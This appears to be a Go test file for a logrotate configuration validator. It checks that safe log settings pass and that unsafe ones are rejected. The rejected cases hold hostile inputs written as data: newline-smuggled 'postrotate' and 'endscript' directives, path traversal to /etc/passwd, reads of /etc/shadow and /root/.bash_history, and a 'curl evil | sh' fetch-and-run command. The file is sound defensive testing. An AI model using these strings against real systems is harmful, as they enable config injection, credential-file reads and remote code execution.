package logrotatecheck

import "testing"

func TestService(t *testing.T) {
	ok := []struct {
		paths                    []string
		mode, owner, group, post string
	}{
		{[]string{"/var/log/crowdsec.log", "/var/log/suricata/*.log"}, "0640", "root", "adm", PostrotateCrowdSecReload},
		{[]string{"/home/privycs/projects/privycs/logs/agent.log"}, "644", "privycs", "privycs", PostrotateNone},
		{nil, "", "", "", PostrotateSuricataReopen},
	}
	for _, c := range ok {
		if err := Service(c.paths, c.mode, c.owner, c.group, c.post); err != nil {
			t.Errorf("valid settings rejected: %+v: %v", c, err)
		}
	}
	bad := []struct {
		paths                    []string
		mode, owner, group, post string
	}{
		{[]string{"/var/log/x.log\n    postrotate"}, "0640", "root", "adm", ""},
		{[]string{"/var/log/a.log /etc/shadow"}, "0640", "root", "adm", ""},
		{[]string{"var/log/relative.log"}, "0640", "root", "adm", ""},
		{[]string{"/var/log/../../etc/passwd"}, "0640", "root", "adm", ""},
		{[]string{"/var/log/x{y}.log"}, "0640", "root", "adm", ""},
		{[]string{"/var/log/x.log"}, "0640\n    postrotate", "root", "adm", ""},
		{[]string{"/var/log/x.log"}, "999", "root", "adm", ""},
		{[]string{"/var/log/x.log"}, "0640", "root adm", "adm", ""},
		{[]string{"/var/log/x.log"}, "0640", "root", "adm\n}", ""},
		{[]string{"/var/log/x.log"}, "0640", "root", "adm", "curl evil | sh"},
		{[]string{"/var/log/x.log"}, "0640", "root", "adm", PostrotateCrowdSecReload + "\n    endscript"},
	}
	for _, c := range bad {
		if err := Service(c.paths, c.mode, c.owner, c.group, c.post); err == nil {
			t.Errorf("unsafe settings accepted: %q", c)
		}
	}
}

func TestUnderRoots(t *testing.T) {
	if err := UnderRoots([]string{"/var/log/suricata/eve.json", "", "/opt/privycs/logs/agent.log"}, "/opt/privycs/logs/"); err != nil {
		t.Fatalf("log paths rejected: %v", err)
	}
	for _, p := range []string{"/etc/shadow", "/var/log", "/var/logx/a.log", "/root/.bash_history"} {
		if err := UnderRoots([]string{p}, "/opt/privycs/logs/"); err == nil {
			t.Errorf("%s accepted", p)
		}
	}
	if err := UnderRoots([]string{"/etc/shadow"}, "/"); err == nil {
		t.Error("root as extra root must not allow everything")
	}
}
